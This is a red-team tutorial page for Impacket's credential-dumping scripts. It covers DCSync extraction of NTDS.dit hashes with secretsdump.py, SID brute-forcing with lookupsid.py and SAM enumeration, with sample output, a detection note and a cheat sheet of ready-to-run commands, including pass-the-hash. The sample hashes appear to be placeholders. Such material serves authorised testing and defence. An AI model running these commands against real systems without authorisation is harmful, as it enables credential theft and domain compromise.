---
title: Impacket: Credential dumping
package: impacket
summary: Remote secrets and NTDS.dit dumping
tags:
  - red-team
---

# Impacket Sub-Documentation: Category 2 - Credential Extraction & Secrets Dumping

## 1. Overview & Scope

* **Category Focus:** Remote extraction of security identifiers, local account databases (SAM), LSA secrets, DPAPI keys, and Active Directory database credentials (`NTDS.dit`).

* **Primary Objective:** Retrieve stored password hashes, cached domain credentials, Kerberos keys, and user/group SIDs without relying on agent installations on target hosts.

* **Included Scripts:**

  * `secretsdump.py` — Complete remote secrets dumping engine (SAM, LSA Secrets, DPAPI, NTDS.dit).

  * `samrdump.py` — Enumerates SAM database users and group memberships via MSRPC.

  * `lookupsid.py` — Brute-forces Security Identifiers (SIDs) over MSRPC/SMB to enumerate users, domain admins, and groups.

## 2. Essential Parameters & Tool Reference Table

| Tool Name | Core Purpose | Key Specific Flags | Recommended Usage / Notes |
| ----- | ----- | ----- | ----- |
| `secretsdump.py` | Credential and hash dumping | `-just-dc`, `-just-dc-ntlm`, `-just-dc-user`; offline: `-sam`/`-security`/`-system`/`-ntds` (hive paths) | Against a remote target it dumps SAM, LSA secrets and (on a DC) NTDS.dit by default. `-just-dc*` restrict to domain data via DRSUAPI; VSS is used on non-DC hosts. |
| `samrdump.py` | SAM enumeration via RPC | Standard connection flags (`-dc-ip`, `-hashes`) | Enumerates user accounts and security groups via SAMR RPC interface. |
| `lookupsid.py` | SID range brute-forcing | `[maxRid]` (e.g., `1000` or `5000`) | Brute-forces user RIDs (`S-1-5-21-...-500`) to map active accounts even when anonymous enumeration is partially restricted. |

## 3. Practical Examples

### Example 1: Full Domain Credential Extraction via `secretsdump.py`

#### Scenario

As a Domain Administrator, perform a remote DCSync / NTDS extraction against Domain Controller `10.10.10.10` to retrieve all domain account password hashes.

#### Command Input

```bash
python3 secretsdump.py target.local/administrator:AdminPass2026!@10.10.10.10 -just-dc -outputfile domain_hashes

```

#### Command Breakdown

* `secretsdump.py`: Core extraction utility.

* `target.local/administrator:AdminPass2026!@10.10.10.10`: Domain, privileged user credentials, and Domain Controller IP.

* `-just-dc`: Extracts `NTDS.dit` data (NTLM hashes and Kerberos keys) over the Directory Replication Service Remote Protocol (DRSR), without Volume Shadow Copy (VSS). Use `-just-dc-ntlm` for NTLM hashes only.

* `-outputfile domain_hashes`: Writes output files (`domain_hashes.ntds`, `domain_hashes.sam`, etc.).

#### Sample Output

```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Target system bootKey: 0x8a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d
[*] Dumping Domain Credentials (active domain max_id: 2104)
[*] Using DRSR conducting DCSync
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5f4dcc3b5aa765d61d8327deb882cf99:::
jdoe:1104:aad3b435b51404eeaad3b435b51404ee:e10adc3949ba59abbe56e057f20f883e:::
[*] Cleaning up...

```

#### Output Analysis

* **High-Value Assets:** Retrieved `krbtgt` NTLM hash (`5f4dcc3b5aa7...`), enabling Golden Ticket creation (`ticketer.py`).

* **Complete Inventory:** All domain accounts and associated NTLM hashes dumped to disk without dropping binaries on the host.

### Example 2: SID Brute-Forcing via `lookupsid.py`

#### Scenario

Using low-privilege or null-session credentials, brute-force domain SIDs on target host `10.10.10.50` up to RID `2000` to enumerate user accounts and domain groups.

#### Command Input

```bash
python3 lookupsid.py target.local/guest:""@10.10.10.50 2000

```

#### Command Breakdown

* `lookupsid.py`: Invokes SID lookup script.

* `target.local/guest:""@10.10.10.50`: Account credentials (in this case, an empty guest account password).

* `2000`: Maximum RID depth to query.

#### Sample Output

```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Brute forcing SIDs at 10.10.10.50
[*] Domain SID is: S-1-5-21-38472918-1928374-129384
500: TARGET\Administrator (SidTypeUser)
501: TARGET\Guest (SidTypeUser)
512: TARGET\Domain Admins (SidTypeGroup)
513: TARGET\Domain Users (SidTypeGroup)
1105: TARGET\svc_sql (SidTypeUser)

```

#### Output Analysis

* **Domain SID:** Identified base domain SID (`S-1-5-21-38472918-1928374-129384`).

* **Mapped Accounts:** Discovered domain accounts (`svc_sql` at RID 1105) for follow-up targeting (e.g., password spraying or Kerberoasting).

## 4. Key Considerations & Best Practices

* **DCSync Detection:** Running `secretsdump.py` with `-just-dc` invokes DRSR replication. Security operations centers (SOC) monitor Event ID 4662 (An operation was performed on an object) for directory replication rights (`DS-Replication-Get-Changes-All`).

* **VSS vs DCSync:** When target host is a non-DC Windows server, `secretsdump.py` automatically resorts to reading registry hives (`SAM`, `SYSTEM`, `SECURITY`) or extracting VSS copies.

* **Pass-the-Hash Integration:** All tools in this category fully support Pass-the-Hash via `-hashes :NTLM_HASH`.

## 5. Quick Cheat Sheet

```bash
# 1. Full DCSync Domain Hash Dump
python3 secretsdump.py domain/admin:pass@10.10.10.10 -just-dc

# 2. Remote dump of a host (SAM + LSA secrets + cached creds, by default)
python3 secretsdump.py domain/admin:pass@10.10.10.50

# 3. Off-line NTDS.dit Parsing (Local files)
python3 secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL

# 4. Enumerate Domain SIDs / Users
python3 lookupsid.py domain/user:pass@10.10.10.10 5000

# 5. SAM User Enumeration via RPC
python3 samrdump.py domain/user:pass@10.10.10.50

```
